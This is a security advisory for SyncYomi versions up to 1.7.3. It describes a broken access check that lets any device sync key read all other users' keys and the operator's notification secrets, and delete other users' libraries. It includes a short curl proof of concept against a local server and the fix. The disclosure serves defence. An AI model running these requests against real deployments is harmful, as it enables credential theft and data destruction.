---
title: Any API key can read all keys and secrets
summary: Anyone holding one SyncYomi device sync key can read every other user's key and the server's notification passwords, then read, overwrite or delete their synced libraries.
ghsa: GHSA-9qxr-8ppj-8jh2
repo: syncyomi/syncyomi
severity: high
cvss: CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:H
score: 8.8
cwes: [CWE-863]
ecosystem: go
packages:
  - { name: github.com/SyncYomi/SyncYomi, affected: '<= 1.7.3', patched: 1.7.4 }
fixes:
  - https://github.com/syncyomi/syncyomi/pull/312
credits:
  - { login: NotAFlightRisk, role: reporter }
  - { login: kaiserbh, role: remediation_developer }
timeline:
  - { date: 2026-10-28, event: reported }
  - { date: 2026-10-29, event: patched }
  - { date: 2026-10-29, event: released, note: 1.7.4 }
  - { date: 2026-10-29, event: published }
links:
  - { label: 1.7.4 release notes, url: 'https://github.com/syncyomi/syncyomi/releases/tag/v1.7.4' }
---

## Summary

SyncYomi mounts its management endpoints (`/api/keys`, `/api/notification`, `/api/config`, `/api/logs`) behind the `IsAuthenticated` middleware, which accepts any valid API key, instead of the session-only `IsSessionAuthenticated` middleware it already uses for `/sync/admin`. An API key is the per-device sync credential the README tells operators to hand to each user ("treat each API key as a unique user"), so any single key holder can read every other key's secret through `GET /api/keys` and read the operator's configured notification credentials through `GET /api/notification`, as well as mint and delete keys. Reading another user's key then gives full read, overwrite and delete of their synced library, and deleting a key cascade-deletes all of that user's data.

## Proof of concept

```bash
H=http://127.0.0.1:8282
# operator setup over the web session: two user keys + a Discord notification
curl -sc j -XPOST $H/api/auth/onboard  -d '{"username":"op","password":"op-pw-123"}'
curl -sc j -XPOST $H/api/auth/login    -d '{"username":"op","password":"op-pw-123"}'
K1=$(curl -sb j -XPOST $H/api/keys -d '{"name":"alice","scopes":[]}' | jq -r .key)
     curl -sb j -XPOST $H/api/keys -d '{"name":"bob","scopes":[]}'
     curl -sb j -XPOST $H/api/notification -d '{"name":"x","type":"DISCORD","token":"SECRET"}'

# attacker holds only Alice's key K1, no session cookie:
curl -s $H/api/keys         -H "X-API-Token: $K1"   # -> every key incl. bob's secret
curl -s $H/api/notification -H "X-API-Token: $K1"   # -> the Discord token in plaintext
```

`GET /api/keys` returns both keys' secrets; `GET /api/notification` returns the `SECRET` token; `POST /api/keys` and `DELETE /api/keys/{key}` also succeed with K1 alone, while the same requests with no credential return 401.

## Impact

Any holder of one API key (an ordinary device sync token) obtains every other user's API key, the operator's third-party notification credentials (Discord/Telegram/Pushover tokens, SMTP password, webhook URLs), and the ability to mint keys and delete other users' keys, the last of which cascade-deletes their synced library.

Moving `/keys`, `/notification`, `/config` and `/logs` into the `IsSessionAuthenticated` group, as `/sync/admin` already is, closes it while leaving `/sync` and `/events` under API-key auth.
